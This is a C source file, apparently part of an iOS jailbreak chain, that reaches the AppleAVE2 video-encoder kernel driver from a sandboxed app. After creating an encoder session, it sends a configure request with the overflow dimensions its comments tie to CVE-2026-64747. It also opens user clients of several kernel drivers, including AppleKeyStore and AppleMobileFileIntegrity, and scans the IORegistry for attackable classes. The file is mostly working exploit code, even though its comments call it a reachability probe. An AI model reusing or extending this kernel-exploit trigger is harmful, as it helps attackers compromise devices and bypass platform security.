// jb_ave2.c — AppleAVE2 reachability probe (CVE-2026-64747 family).
//
// This is the FIRST real step of the kernel chain, not the primitive. It
// answers one question on the actual device:
//
//   can a sandboxed, sideloaded app on 26.1 reach AppleAVE2UserClient,
//   open it, create an encoder session, and drive the configure gate?
//
// The wire format is the public RE of CVE-2026-64747
// (eddinos2/CVE-2026-64747, out/cve/64747_ave2_wire.h):
//   sel1 CREATE     in 0x920  out 0x28
//   sel4 CONFIGURE  in 0x1a0a0 out 0x20, ASYNC ONLY
//                   (kernel gate IO_Config:337 rejects the sync path
//                    before any validation).
//
// The overflow dimensions (64656x8080, HEVC 10-bit multipass) are fired
// ONLY after sel1 returned a non-zero session cookie. Without a session
// the configure gate cannot be reached, so this probe never fires the
// overflow blindly on launch. If create fails (wrong kext version string
// on a given build, sandbox denial, missing session params) the probe
// stops at that gate and reports the exact kernel return code.
//
// Nothing here is a kread/kwrite primitive. jb_uaf_open() logs the
// result and still refuses: a reached user client is a door, not a key.
#include <stdint.h>
#include <stddef.h>
#include <string.h>
#include <stdlib.h>
#include <mach/mach.h>
#include <mach/mach_time.h>
#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>
#include "jb_proto.h"

#define AVE2_SEL_CREATE     1u
#define AVE2_SEL_CONFIGURE  4u

#define AVE2_CREATE_IN      0x920u
#define AVE2_CREATE_OUT     0x28u
#define AVE2_CONF_IN        0x1a0a0u
#define AVE2_CONF_OUT       0x20u

// create-struct fields (64747_ave2_wire.h)
#define AVE2_C_OFF_VERSION  0x28u    // char[15], must equal kext version
#define AVE2_C_OFF_LOGIDX   0x808u   // u64, must exceed kernel counter
#define AVE2_C_OFF_LOGLEVEL 0x910u   // s32 >= 1
#define AVE2_C_OFF_LOGCOUNT 0x914u   // s32 > 0
#define AVE2_C_OFF_ENCTYPE  0x918u   // s32 >= 1

// configure-struct absolute offsets (64747_ave2_wire.h)
#define AVE2_F_WIDTH        0xd90u
#define AVE2_F_HEIGHT       0xd94u
#define AVE2_F_ENCTYPE      0x3204u
#define AVE2_F_SLICES       0x2ffcu
#define AVE2_F_NUMVIEWS     0x3130u
#define AVE2_F_NUMLAYERS    0x312cu
#define AVE2_F_P6           0x2f64u  // chroma; 2 = 4:2:0
#define AVE2_F_P8           0x2f68u  // bit depth; 10
#define AVE2_F_P9           0x2f74u  // byte; bit0 must be 0

// Last probe result, so the launcher UI can show it (jb_log is stderr only).
static struct jb_ave2_info g_last;
static int g_have_last;

const struct jb_ave2_info *jb_ave2_last(void)
{
    return g_have_last ? &g_last : 0;
}

static void ave2_save(const struct jb_ave2_info *info)
{
    g_last = *info;
    g_have_last = 1;
}

static int ave2_cfstr(CFTypeRef v, char *out, size_t cap)
{
    if (!v || !out || cap < 2) return -1;
    if (CFGetTypeID(v) == CFStringGetTypeID()) {
        if (!CFStringGetCString((CFStringRef)v, out, (CFIndex)cap,
                                kCFStringEncodingUTF8))
            return -1;
        return out[0] ? 0 : -1;
    }
    if (CFGetTypeID(v) == CFDataGetTypeID()) {
        CFDataRef d = (CFDataRef)v;
        CFIndex n = CFDataGetLength(d);
        if (n <= 0) return -1;
        if (n > (CFIndex)cap - 1) n = (CFIndex)cap - 1;
        memcpy(out, CFDataGetBytePtr(d), (size_t)n);
        out[n] = 0;
        // kernel strings can arrive NUL-padded; trim trailing NULs
        while (n > 0 && out[n - 1] == 0) out[--n] = 0;
        return n > 0 ? 0 : -1;
    }
    return -1;
}

static int ave2_key(io_registry_entry_t e, const char *key,
                    char *out, size_t cap)
{
    CFStringRef k = CFStringCreateWithCString(kCFAllocatorDefault, key,
                                              kCFStringEncodingUTF8);
    if (!k) return -1;
    CFTypeRef v = IORegistryEntryCreateCFProperty(e, k, kCFAllocatorDefault, 0);
    CFRelease(k);
    if (!v) return -1;
    int rc = ave2_cfstr(v, out, cap);
    CFRelease(v);
    return rc;
}

// case-insensitive substring, needle already lowercase
static int ave2_key_has(const char *key, const char *needle)
{
    for (const char *s = key; *s; s++) {
        const char *a = s;
        const char *b = needle;
        while (*a && *b) {
            char c = *a;
            if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
            if (c != *b) break;
            a++; b++;
        }
        if (!*b) return 1;
    }
    return 0;
}

// Some builds publish the driver version under a driver-specific key
// instead of CFBundleVersion. Scan property names for *version*, but
// skip the bookkeeping keys that carry "version" in their name and a
// meaningless value (CFBundleInfoDictionaryVersion, IOKitDebug, ...).
static int ave2_scan_props(io_registry_entry_t e, char *out, size_t cap)
{
    CFMutableDictionaryRef props = NULL;
    if (IORegistryEntryCreateCFProperties(e, &props, kCFAllocatorDefault, 0)
            != KERN_SUCCESS || !props)
        return -1;

    CFIndex n = CFDictionaryGetCount(props);
    int rc = -1;
    if (n > 0) {
        const void **ks = calloc((size_t)n, sizeof *ks);
        const void **vs = calloc((size_t)n, sizeof *vs);
        if (ks && vs) {
            CFDictionaryGetKeysAndValues(props, ks, vs);
            for (CFIndex i = 0; i < n; i++) {
                if (CFGetTypeID(ks[i]) != CFStringGetTypeID()) continue;
                char key[96];
                if (!CFStringGetCString((CFStringRef)ks[i], key, sizeof key,
                                        kCFStringEncodingUTF8))
                    continue;
                if (!ave2_key_has(key, "version")) continue;
                if (ave2_key_has(key, "infodictionary")) continue;
                if (ave2_key_has(key, "debug")) continue;
                if (ave2_cfstr((CFTypeRef)vs[i], out, cap) == 0) {
                    rc = 0;
                    break;
                }
            }
        }
        free(ks);
        free(vs);
    }
    CFRelease(props);
    return rc;
}

// The create gate compares in+0x28 against the KEXT's own version string.
// We do not hard-code it: read it from the IORegistry, walking up a few
// parents because the version usually hangs off the provider, not the
// service node itself.
static int ave2_read_version(io_service_t svc, char *out, size_t cap)
{
    static const char *keys[] = {
        "CFBundleVersion", "CFBundleShortVersionString", "Version", "version"
    };
    io_registry_entry_t cur;
    int owned;

    // pass 1: the conventional keys, service node then up to 4 providers
    cur = svc;
    owned = 0;
    for (int depth = 0; depth < 4; depth++) {
        for (unsigned i = 0; i < sizeof(keys) / sizeof(keys[0]); i++) {
            if (ave2_key(cur, keys[i], out, cap) == 0) {
                if (owned) IOObjectRelease(cur);
                return 0;
            }
        }
        io_registry_entry_t parent = 0;
        if (IORegistryEntryGetParentEntry(cur, kIOServicePlane, &parent)
                != KERN_SUCCESS || !parent)
            break;
        if (owned) IOObjectRelease(cur);
        cur = parent;
        owned = 1;
    }
    if (owned) IOObjectRelease(cur);

    // pass 2: property-name scan, same walk
    cur = svc;
    owned = 0;
    for (int depth = 0; depth < 4; depth++) {
        if (ave2_scan_props(cur, out, cap) == 0) {
            if (owned) IOObjectRelease(cur);
            return 0;
        }
        io_registry_entry_t parent = 0;
        if (IORegistryEntryGetParentEntry(cur, kIOServicePlane, &parent)
                != KERN_SUCCESS || !parent)
            break;
        if (owned) IOObjectRelease(cur);
        cur = parent;
        owned = 1;
    }
    if (owned) IOObjectRelease(cur);
    return -1;
}

// CREATE (sel1) then, only on a real session cookie, CONFIGURE (sel4).
static void ave2_session(io_connect_t conn, struct jb_ave2_info *info)
{
    uint8_t *cin = calloc(1, AVE2_CREATE_IN);
    if (!cin) return;
    uint8_t cout[AVE2_CREATE_OUT];
    memset(cout, 0, sizeof cout);

    if (info->version[0])
        memcpy(cin + AVE2_C_OFF_VERSION, info->version, 15);
    *(uint32_t *)(void *)(cin + AVE2_C_OFF_LOGLEVEL) = 1;
    *(uint32_t *)(void *)(cin + AVE2_C_OFF_LOGCOUNT) = 1;
    *(uint32_t *)(void *)(cin + AVE2_C_OFF_ENCTYPE)  = 1;
    *(uint64_t *)(void *)(cin + AVE2_C_OFF_LOGIDX)   = mach_absolute_time();

    size_t osz = sizeof cout;
    kern_return_t kr = IOConnectCallStructMethod(conn, AVE2_SEL_CREATE,
                                                 cin, AVE2_CREATE_IN,
                                                 cout, &osz);
    info->create_kr = (uint32_t)kr;
    if (osz >= 0x20) {
        memcpy(&info->session, cout + 0x00, sizeof info->session);
        memcpy(&info->create_status, cout + 0x18, sizeof info->create_status);
    }
    free(cin);

    // No session => the configure gate is unreachable. Do not poke it.
    if (kr != KERN_SUCCESS || !info->session)
        return;

    uint8_t *in = calloc(1, AVE2_CONF_IN);
    if (!in) return;
    uint8_t out[AVE2_CONF_OUT];
    memset(out, 0, sizeof out);

    // header: dataCnt/mode0/mode1 stay 0 (signed, ">= 0" gate passes)
    *(int32_t *)(void *)(in + AVE2_F_WIDTH)    = 64656;
    *(int32_t *)(void *)(in + AVE2_F_HEIGHT)   = 8080;
    *(int32_t *)(void *)(in + AVE2_F_ENCTYPE)  = 1;   // must equal session
    *(uint32_t *)(void *)(in + AVE2_F_SLICES)  = 1;
    *(uint32_t *)(void *)(in + AVE2_F_NUMVIEWS)= 1;
    *(uint32_t *)(void *)(in + AVE2_F_NUMLAYERS)= 1;
    *(uint32_t *)(void *)(in + AVE2_F_P6)      = 2;   // chroma 4:2:0
    *(uint32_t *)(void *)(in + AVE2_F_P8)      = 10;  // 10-bit
    in[AVE2_F_P9] = 0;                                // p9 bit0 = 0

    mach_port_t wake = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                           &wake) != KERN_SUCCESS) {
        free(in);
        return;
    }
    uint64_t ref = 0;
    size_t cosz = sizeof out;
    kr = IOConnectCallAsyncStructMethod(conn, AVE2_SEL_CONFIGURE,
                                        wake, &ref, 1,
                                        in, AVE2_CONF_IN, out, &cosz);
    info->configure_kr = (uint32_t)kr;
    if (cosz >= 0x1c)
        memcpy(&info->configure_status, out + 0x18,
               sizeof info->configure_status);
    mach_port_mod_refs(mach_task_self(), wake, MACH_PORT_RIGHT_RECEIVE, -1);
    free(in);
}

int jb_ave2_probe(struct jb_ave2_info *info)
{
    if (!info) return -1;
    memset(info, 0, sizeof *info);

    CFMutableDictionaryRef match = IOServiceMatching("AppleAVE2Driver");
    if (!match) { ave2_save(info); return -2; }
    io_service_t svc = IOServiceGetMatchingService(MACH_PORT_NULL, match);
    if (!svc) { ave2_save(info); return -3; }
    info->service_found = 1;
    (void)ave2_read_version(svc, info->version, sizeof info->version);

    io_connect_t conn = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &conn);
    info->open_type1_kr = (uint32_t)kr;
    if (kr == KERN_SUCCESS && conn) {
        info->conn = (uint32_t)conn;
        ave2_session(conn, info);
        IOServiceClose(conn);
        IOObjectRelease(svc);
        ave2_save(info);
        return 0;
    }

    // Fallback: some builds only expose the type-0 client.
    io_connect_t c0 = 0;
    kr = IOServiceOpen(svc, mach_task_self(), 0, &c0);
    info->open_type0_kr = (uint32_t)kr;
    if (kr == KERN_SUCCESS && c0) {
        info->conn = (uint32_t)c0;
        ave2_session(c0, info);
        IOServiceClose(c0);
    }
    IOObjectRelease(svc);
    ave2_save(info);
    return 0;
}

// ---- sandbox IOKit surface ------------------------------------------
// AppleAVE2 answers kIOReturnNotPermitted (0xe00002e2) from this app.
// This list is deliberately short: it answers whether the wall is
// AVE2-specific (IOSurface opens fine) or the sandbox denies the IOKit
// plane wholesale. Type 0 only: one wrong-type open per driver is
// already more risk than a diagnostic needs.
static const char *const g_iokit_names[] = {
    "IOSurfaceRoot",
    "IOAccelerator",
    "AppleJPEGDriver",
    "AppleAVD",
    "AppleAVDDriver",
    "AppleH11ANEInterface",
    "AppleKeyStore",
    "AppleMobileFileIntegrity",
};

static void ave2_copy_name(char *dst, size_t cap, const char *src)
{
    size_t i = 0;
    for (; i + 1 < cap && src[i]; i++) dst[i] = src[i];
    dst[i] = 0;
}

int jb_iokit_probe(struct jb_iokit_info *info)
{
    if (!info) return -1;
    memset(info, 0, sizeof *info);
    for (unsigned i = 0;
         i < sizeof(g_iokit_names) / sizeof(g_iokit_names[0]); i++) {
        if (info->count >= JB_IOKIT_MAX) break;
        const char *nm = g_iokit_names[i];
        CFMutableDictionaryRef m = IOServiceMatching(nm);
        if (!m) continue;
        io_service_t svc = IOServiceGetMatchingService(MACH_PORT_NULL, m);
        if (!svc) continue;
        struct jb_iokit_entry *e = &info->e[info->count++];
        ave2_copy_name(e->name, sizeof e->name, nm);
        e->found = 1;
        e->open_type = 0xffffffffu;
        for (unsigned t = 0; t < 4; t++) e->open_kr[t] = 0xffffffffu;

        // Media user clients can expose several types; sweep them. For
        // the rest one type-0 open is enough (and keeps the blast radius
        // of a bad driver small).
        int sweep = (strncmp(nm, "AppleAVE2", 9) == 0 ||
                     strncmp(nm, "AppleAVD", 8) == 0);
        unsigned types = sweep ? 4u : 1u;
        for (unsigned t = 0; t < types; t++) {
            io_connect_t c = 0;
            kern_return_t kr = IOServiceOpen(svc, mach_task_self(), t, &c);
            e->open_kr[t] = (uint32_t)kr;
            if (kr == KERN_SUCCESS && c) {
                if (e->open_type == 0xffffffffu) e->open_type = t;
                IOServiceClose(c);
            }
        }
        IOObjectRelease(svc);
    }
    return 0;
}

// ---- IORegistry class scan ------------------------------------------
static int class_interesting(const char *n)
{
    static const char *need[] = {
        "avd", "ave", "ane", "agx", "gpu", "jpeg", "keystore", "surface", "isp"
    };
    for (unsigned i = 0; i < sizeof(need) / sizeof(need[0]); i++)
        if (ave2_key_has(n, need[i])) return 1;
    return 0;
}

int jb_iokit_classes(struct jb_iokit_classes *out)
{
    if (!out) return -1;
    memset(out, 0, sizeof *out);

    CFMutableDictionaryRef m = IOServiceMatching("IOService");
    if (!m) return -2;
    io_iterator_t it = 0;
    if (IOServiceGetMatchingServices(MACH_PORT_NULL, m, &it)
            != KERN_SUCCESS || !it)
        return -3;

    io_object_t obj;
    while ((obj = IOIteratorNext(it))) {
        out->total++;
        io_name_t cls;
        if (IOObjectGetClass(obj, cls) == KERN_SUCCESS &&
            class_interesting(cls)) {
            int dup = 0;
            for (uint32_t i = 0; i < out->count; i++)
                if (!strcmp(out->c[i].name, cls)) { dup = 1; break; }
            if (!dup && out->count < JB_IOKIT_CLASSES) {
                struct jb_iokit_class *e = &out->c[out->count++];
                ave2_copy_name(e->name, sizeof e->name, cls);
                io_connect_t c = 0;
                kern_return_t kr = IOServiceOpen(obj, mach_task_self(), 0,
                                                 &c);
                e->open_kr = (uint32_t)kr;
                if (kr == KERN_SUCCESS && c) IOServiceClose(c);
            }
        }
        IOObjectRelease(obj);
    }
    IOObjectRelease(it);
    return 0;
}
